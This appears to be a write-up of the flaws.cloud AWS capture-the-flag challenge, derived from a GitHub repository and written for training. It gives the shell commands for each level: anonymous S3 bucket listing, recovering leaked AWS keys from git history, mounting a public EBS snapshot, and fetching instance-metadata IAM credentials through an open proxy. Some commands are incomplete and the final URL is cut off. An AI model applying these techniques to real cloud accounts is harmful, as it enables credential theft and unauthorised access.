# flaws.cloud

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-038AB6B815FB11B1`
> Repository: mzet-/ctf-writeups
> Original path: flaws.cloud/flaws.cloud.md
> Source: https://github.com/mzet-/ctf-writeups/blob/064909ec5c7f2efd92b7d3a78744dddf7d91b8af/flaws.cloud/flaws.cloud.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** Unknown
**Difficulty:** 

## Description

Vulnerability: bucket's listing access permission set to "Everyone"

## Concept

Vulnerability: bucket's listing access permission set to "Everyone"

## Objective

Reproduce the documented solution for flaws.cloud and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Level 1: http://flaws.cloud
- Level 3: http://level3-9afd3927f195e10225021a578e6f78df.flaws.cloud
- Level 4: http://level4-1156739cfb264ced6de514971a4bef68.flaws.cloud
- Level 5: http://level5-d2891f604d2061b6977c2481b0c8333e.flaws.cloud/243f422c/

## Tools

curl, python, file, git

## Phases

### analysis: Level 1: http://flaws.cloud

Vulnerability: bucket's listing access permission set to "Everyone"

Documented artifact:
# determine region
$ host flaws.cloud
$ host 
# list bucket content
$ aws s3 ls s3://flaws.cloud/ --no-sign-request --region us-west-2
# get interesting file
$ aws s3 cp s3://flaws.cloud/secret-dd02c7c.html --no-sign-request --region us-west-2 secret-dd02c7c.html
$ cat secret-dd02c7c.html

### analysis: Level 3: http://level3-9afd3927f195e10225021a578e6f78df.flaws.cloud

Vulnerability: bucket listing access to 'Everyone' + leaking AWS keys by accidently commiting it to git repo kept in the bucket

Documented artifact:
$ aws s3 ls http://level3-9afd3927f195e10225021a578e6f78df.flaws.cloud --no-sign-request --region us-west-2
# download content of the bucket:
$ aws s3 sync s3://level3-9afd3927f195e10225021a578e6f78df.flaws.cloud/ . --no-sign-request --region us-west-2
# retreive secret from git history: 
$ git log 
$ git stash
$ git checkout f7cebc46b471ca9838a0bdd1074bb498a3f84c87
$ cat secret.txt
# create new profile with found AWS keys & list all available buckets for this account:
$ aws configure --profile flaws.cloud
$ aws --profile flaws s3 ls

### analysis: Level 4: http://level4-1156739cfb264ced6de514971a4bef68.flaws.cloud

Vulnerability: snapshot of EC2 instance is made accessible to all AWS users (is made 'Public')

Documented artifact:
# identify DNS name of EC2 instance:
$ host 4d0cf09b9b2d761a7d87be99d17507bce8b86f3b.flaws.cloud

# look for snapshot of ec2-35-165-182-7.us-west-2.compute.amazonaws.com machine:

# first get identity of keys that are used (to filter snapshots only for this user)
$ aws --profile flaws.cloud sts get-caller-identity
# get all snapshots of this (owner-id) user. Note that request is done by other AWS user
$ aws --profile mzetAccount ec2 describe-snapshots --owner-id 975426262029 --region us-west-2

OR (filter by volume-id):

$ aws --profile flaws.cloud ec2 describe-instances | grep -i volumeid
# get all snapshots of this volume
$ aws --profile mzetAccount ec2 describe-snapshots --filter "Name=volume-id,Values=vol-04f1c039bc13ea950" --region us-west-2

# create volume from the snapshot:
$ aws --profile mzetAccount ec2 create-volume --availability-zone us-west-2a --region us-west-2  --snapshot-id  snap-0b49342abd1bdcb89

# In AWS Console:
# create EC2 instance with second volume (snap-0b49342abd1bdcb89) attached

# SSH into created instance:
$ ssh -i ".ssh/key.pem" @
$ sudo mount /dev/xvdb1 /mnt
$ cat /mnt/home/ubuntu/setupNginx.sh

### analysis: Level 5: http://level5-d2891f604d2061b6977c2481b0c8333e.flaws.cloud/243f422c/

Vulnerability: exposed proxy which doesn't restrict access to instance's meta-data server and private IP range

Documented artifact:
# attempt to access meta-adata via proxy
$ curl http://4d0cf09b9b2d761a7d87be99d17507bce8b86f3b.flaws.cloud/proxy/{target_ip}/

# access instance's credentials via proxy (flaws is a role with which instanse is associated)
$ curl http://4d0cf09b9b2d761a7d87be99d17507bce8b86f3b.flaws.cloud/proxy/{target_ip}/latest/meta-data/iam/security-credentials/flaws

# use exposed credentials (from the command above) to list level6 bucket:
$ export AWS_SESSION_TOKEN=""
$ AWS_ACCESS_KEY_ID='' AWS_SECRET_ACCESS_KEY='' aws s3 ls --recursive s3://level6-cc4c404a8a8b876167f5e70a7d8c9880.flaws.cloud

### analysis: Level 6: level6-cc4c404a8a8b876167f5e70a7d8c9880.flaws.cloud/ddcc78ff/

Vulnerability: excessive perimssions ('SecurityAudit' policy) are given

Documented artifact:
# confirm your 'level6' identity:
$ aws --profile flaws.cloud3 iam get-user
OR
$ aws --profile flaws.cloud3 sts get-caller-identity

# run scout2 tool: 
$ python Scout2.py --profile flaws.cloud3

# identify/confirm policies attached to 'level6' user (scout2 output should catch your attention on this):
$ aws --profile flaws.cloud3 iam list-attached-user-policies --user-name Level6

# get info about 'list_apigateway' policy:
$ aws --profile flaws.cloud3 iam get-policy --policy-arn "arn:aws:iam::975426262029:policy/list_apigateways"
$ aws --profile flaws.cloud3 iam get-policy-version --policy-arn "arn:aws:iam::975426262029:policy/list_apigateways" --
version-id v4

# AWS API gateways are commonly used to run AWS Lambda managed code, let's whether that's the case here:
$ aws --region us-west-2 --profile flaws.cloud3 lambda list-functions
$ aws --region us-west-2 --profile flaws.cloud3 lambda get-policy --function-name Level6
$ aws --profile flaws.cloud3 --region us-west-2 apigateway get-stages --rest-api-id "s33ppypa75"

# finally, using: we can construct Lambda function URL:
https://.execute-api..amazonaws.com//
https://s33ppypa75.execut

## Source

- Repository: `mzet-/ctf-writeups`
- Path: `flaws.cloud/flaws.cloud.md`
- Commit: `064909ec5c7f2efd92b7d3a78744dddf7d91b8af`
- URL: https://github.com/mzet-/ctf-writeups/blob/064909ec5c7f2efd92b7d3a78744dddf7d91b8af/flaws.cloud/flaws.cloud.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
